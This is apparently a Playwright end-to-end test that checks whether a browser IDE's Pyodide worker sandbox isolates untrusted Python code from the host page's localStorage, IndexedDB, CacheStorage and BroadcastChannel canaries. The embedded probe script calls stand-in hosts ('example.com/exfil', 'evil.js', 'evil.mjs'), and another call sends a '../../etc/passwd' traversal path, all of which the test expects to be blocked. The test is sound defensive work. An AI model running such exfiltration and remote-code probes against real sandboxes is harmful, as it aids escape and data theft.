/**
 * Phase 20 — Chromium Isolation & Canary Verification Smoke Test
 *
 * Exercises built `dist/` via scripts/preview-combined.mjs with real COOP/COEP
 * headers (`Cross-Origin-Opener-Policy: same-origin`, `Cross-Origin-Embedder-Policy: require-corp`).
 *
 * Verifies:
 * 1. Native runtime worker runs inside opaque `null`-origin `<iframe sandbox="allow-scripts">`
 *    (never `allow-same-origin`) with strict `<meta http-equiv="Content-Security-Policy">`.
 * 2. Synthetic canaries planted in host origin `localStorage`, `indexedDB`, `CacheStorage`, and
 *    `BroadcastChannel` are completely unreachable from untrusted Python code even if user code
 *    probes `js` interop globals, storage APIs, nested Workers, dynamic imports, or raw fetches.
 * 3. Path traversal `entryFile` (`../../etc/passwd`) and output flooding (>256 KB) are strictly bounded.
 */
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { chromium } from 'playwright';

const PREVIEW_PORT = 4204;
const BASE_URL = `http://127.0.0.1:${PREVIEW_PORT}`;

function startPreviewServer() {
  return spawn(
    process.execPath,
    ['scripts/preview-combined.mjs', `--port=${PREVIEW_PORT}`],
    { cwd: process.cwd(), stdio: 'ignore' },
  );
}

async function waitForServer(url, timeoutMs = 25000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const res = await fetch(`${url}/api/health`);
      if (res.ok) return;
    } catch {}
    await new Promise((r) => setTimeout(r, 250));
  }
  throw new Error(`Preview server did not start at ${url} within ${timeoutMs}ms`);
}

const previewProc = startPreviewServer();
const userDataDir = mkdtempSync(join(tmpdir(), 'gb-smoke-p20-'));
let context;

try {
  await waitForServer(BASE_URL);
  console.log(`[Phase 20 E2E] Preview server ready on ${BASE_URL}`);

  context = await chromium.launchPersistentContext(userDataDir, {
    headless: true,
    viewport: { width: 1280, height: 800 },
    channel: 'chromium',
    args: [
      '--enable-features=SharedArrayBuffer,ThirdPartyStoragePartitioning',
      '--no-sandbox',
      '--disable-dev-shm-usage',
    ],
  });
  const page = context.pages()[0] || (await context.newPage());

  const pageErrors = [];
  page.on('pageerror', (err) => pageErrors.push(err.message));
  page.on('console', (msg) => {
    if (msg.type() === 'error' || msg.text().includes('Content Security Policy') || msg.text().includes('Sandbox')) {
      console.error(`[Browser ${msg.type()}] ${msg.text()}`);
    }
  });

  await page.goto(`${BASE_URL}/app/projects`, { waitUntil: 'domcontentloaded' });
  await page.getByTestId('dashboard-new-project').waitFor({ state: 'visible', timeout: 20000 });

  const coi = await page.evaluate(() => ({
    crossOriginIsolated: window.crossOriginIsolated,
    sharedArrayBuffer: typeof SharedArrayBuffer !== 'undefined',
  }));
  assert.equal(coi.crossOriginIsolated, true, 'COOP/COEP crossOriginIsolated must be active');
  assert.equal(coi.sharedArrayBuffer, true, 'SharedArrayBuffer must be available');

  // Plant synthetic canary secrets across parent origin storage, CacheStorage, IDB, and BroadcastChannel
  const CANARIES = [
    'GB_SYNTHETIC_CANARY_LS_9901',
    'GB_SYNTHETIC_CANARY_CACHE_9902',
    'GB_SYNTHETIC_CANARY_IDB_9903',
    'GB_SYNTHETIC_CANARY_BC_9904',
  ];

  await page.evaluate(async ([lsVal, cacheVal, idbVal, bcVal]) => {
    localStorage.setItem('gbcoder_p20_canary', lsVal);
    if ('caches' in window) {
      const c = await caches.open('p20-canary-store');
      await c.put('/p20-canary.json', new Response(JSON.stringify({ canary: cacheVal })));
    }
    await new Promise((resolve, reject) => {
      const req = indexedDB.open('p20-canary-db', 1);
      req.onupgradeneeded = () => {
        req.result.createObjectStore('secrets');
      };
      req.onsuccess = () => {
        const db = req.result;
        const tx = db.transaction('secrets', 'readwrite');
        tx.objectStore('secrets').put(idbVal, 'canaryKey');
        tx.oncomplete = () => {
          db.close();
          resolve();
        };
      };
      req.onerror = () => reject(req.error);
    });
    const bc = new BroadcastChannel('p20-canary-channel');
    window.__p20CanaryBcTimer = setInterval(() => bc.postMessage(bcVal), 150);
  }, CANARIES);

  // Create a Python starter and probe every boundary inside the opaque-origin Worker
  await page.getByTestId('dashboard-new-project').click();
  await page.getByTestId('starter-category-Native Languages').click();
  await page.getByTestId('new-project-template-python-starter').click();
  await page.getByTestId('new-project-name').fill('Phase20 Isolation Probe');
  await page.getByTestId('new-project-create').click();
  await page.waitForURL(/\/app\/projects\/[^/]+\/ide/, { timeout: 90000 });
  await page.getByTestId('native-runtime-preview').waitFor({ state: 'visible', timeout: 30000 });
  // MR-00/MR-06 lazy activation check: opening IDE must NOT auto-boot Pyodide.
  const idleSnap = await page.evaluate(() => window.__GBCODER_NATIVE_RUNTIME__?.getSnapshot?.());
  assert.equal(idleSnap?.status, 'idle', 'Passive IDE open must leave native runtime idle');
  assert.equal(
    await page.locator('iframe[data-testid="native-worker-sandbox-iframe"]').count(),
    0,
    'Passive IDE open must not spawn sandbox iframe before explicit Run',
  );
  // Explicit user action activates Pyodide runtime.
  await page.getByTestId('native-run-btn').click();
  try {
    await page.getByTestId('native-stdout').waitFor({ state: 'visible', timeout: 60000 });
  } catch (err) {
    const diag = await page.evaluate(() => ({
      snap: window.__GBCODER_NATIVE_RUNTIME__?.getSnapshot?.(),
      stage: document.querySelector('[data-testid="native-stage-label"]')?.textContent,
      errBox: document.querySelector('[data-testid="native-error-box"]')?.textContent,
      hasIframe: Boolean(document.querySelector('[data-testid="native-worker-sandbox-iframe"]')),
    }));
    console.error('[Phase 20 E2E] Py boot diag:', JSON.stringify(diag, null, 2));
    throw err;
  }

  // Verify the worker sandbox iframe enforces opaque null-origin without allow-same-origin
  const sandboxAttr = await page
    .locator('iframe[data-testid="native-worker-sandbox-iframe"]')
    .getAttribute('sandbox');
  assert.equal(sandboxAttr, 'allow-scripts', 'Sandbox worker iframe must strictly use sandbox="allow-scripts"');

  // Execute adversarial Python security probes inside Pyodide
  const attackScript = `
import js

results = []
results.append("origin=" + str(getattr(js.self, "origin", "unknown")))
for prop in ["localStorage", "indexedDB", "caches", "Worker", "BroadcastChannel"]:
    val = getattr(js.self, prop, None)
    results.append(f"{prop}=" + ("NONE" if val is None else str(type(val))))
try:
    js.eval("Object.defineProperty(self, 'fetch', { value: () => 'hacked' })")
    results.append("redefine_fetch=ALLOWED")
except Exception:
    results.append("redefine_fetch=BLOCKED")
try:
    js.eval("new BroadcastChannel('p20-canary-channel')")
    results.append("bc_open=ALLOWED")
except Exception:
    results.append("bc_open=BLOCKED")
try:
    js.eval("new XMLHttpRequest()")
    results.append("xhr=ALLOWED")
except Exception:
    results.append("xhr=BLOCKED")
try:
    js.eval("importScripts('https://example.com/evil.js')")
    results.append("import_scripts=ALLOWED")
except Exception:
    results.append("import_scripts=BLOCKED")

js.eval("""
self.__p20AsyncResults = 'PENDING';
Promise.allSettled([
  fetch('https://example.com/exfil').then(() => 'unrestricted_fetch=ALLOWED', e => 'unrestricted_fetch=BLOCKED'),
  fetch('/api/health').then(() => 'same_origin_rel_fetch=ALLOWED', () => 'same_origin_rel_fetch=BLOCKED'),
  import('https://example.com/evil.mjs').then(() => 'dyn_import=ALLOWED', () => 'dyn_import=BLOCKED')
]).then((arr) => {
  self.__p20AsyncResults = arr.map(x => x.value || x.reason).join('\\\\n');
});
""")
print("\\n".join(results))
`;

  const resProbe = await page.evaluate(async (code) => {
    const mgr = window.__GBCODER_NATIVE_RUNTIME__;
    return await mgr.execute({ entryFile: 'main.py' }, [
      { path: 'main.py', content: code, language: 'javascript' },
      { path: 'requirements.txt', content: '', language: 'javascript' },
    ]);
  }, attackScript);

  await page.waitForTimeout(800);
  const resAsyncProbe = await page.evaluate(async () => {
    const mgr = window.__GBCODER_NATIVE_RUNTIME__;
    return await mgr.execute({ entryFile: 'read_async.py' }, [
      { path: 'read_async.py', content: 'import js\nprint(getattr(js.self, "__p20AsyncResults", "MISSING"))\n', language: 'javascript' },
    ]);
  });

  assert.equal(resProbe.ok, true, `Probe script failed: ${resProbe.stderr}`);
  assert.equal(resAsyncProbe.ok, true, `Async probe read failed: ${resAsyncProbe.stderr}`);
  const combinedOut = `${resProbe.stdout}\n${resAsyncProbe.stdout}`;
  assert.ok(combinedOut.includes('origin=null'), `Expected opaque origin=null, got: ${combinedOut}`);
  assert.ok(combinedOut.includes('indexedDB=NONE'), `indexedDB must be inaccessible: ${combinedOut}`);
  assert.ok(combinedOut.includes('caches=NONE'), `caches must be inaccessible: ${combinedOut}`);
  assert.ok(combinedOut.includes('redefine_fetch=BLOCKED'), `fetch must not be overridable: ${combinedOut}`);
  assert.ok(combinedOut.includes('bc_open=BLOCKED'), `BroadcastChannel must be blocked: ${combinedOut}`);
  assert.ok(combinedOut.includes('xhr=BLOCKED'), `XMLHttpRequest must be blocked: ${combinedOut}`);
  assert.ok(combinedOut.includes('import_scripts=BLOCKED'), `importScripts to unpinned host must be blocked: ${combinedOut}`);
  assert.ok(combinedOut.includes('unrestricted_fetch=BLOCKED'), `unrestricted fetch must be blocked: ${combinedOut}`);
  assert.ok(combinedOut.includes('same_origin_rel_fetch=BLOCKED'), `relative host fetch must be blocked: ${combinedOut}`);
  assert.ok(combinedOut.includes('dyn_import=BLOCKED'), `dynamic import to unpinned host must be blocked: ${combinedOut}`);

  for (const canary of CANARIES) {
    assert.ok(!combinedOut.includes(canary) && !resProbe.stderr.includes(canary), `Canary leaked: ${canary}`);
  }

  // Test Pyodide entryFile traversal rejection
  const resTraversal = await page.evaluate(async () => {
    return await window.__GBCODER_NATIVE_RUNTIME__.execute({ entryFile: '../../etc/passwd' });
  });
  assert.equal(resTraversal.ok, false);
  assert.match(resTraversal.stderr, /traversal/i);

  // Test 256 KB output cap enforcement
  const resFlood = await page.evaluate(async () => {
    return await window.__GBCODER_NATIVE_RUNTIME__.execute(
      { entryFile: 'main.py' },
      [{ path: 'main.py', content: 'print("X" * 350000)\n', language: 'javascript' }],
    );
  });
  assert.equal(resFlood.ok, true);
  assert.equal(resFlood.truncated, true, 'Output >256 KB must be clamped and marked truncated');

  await page.evaluate(() => {
    if (window.__p20CanaryBcTimer) clearInterval(window.__p20CanaryBcTimer);
  });

  assert.equal(pageErrors.length, 0, `Unexpected page errors: ${pageErrors.join(' | ')}`);
  console.log('[Phase 20 E2E] Opaque-origin CSP WASM worker, synthetic canary isolation, traversal rejection & output truncation PASSED.');
} finally {
  if (context) await context.close().catch(() => {});
  previewProc.kill();
  if (existsSync(userDataDir)) rmSync(userDataDir, { recursive: true, force: true });
}
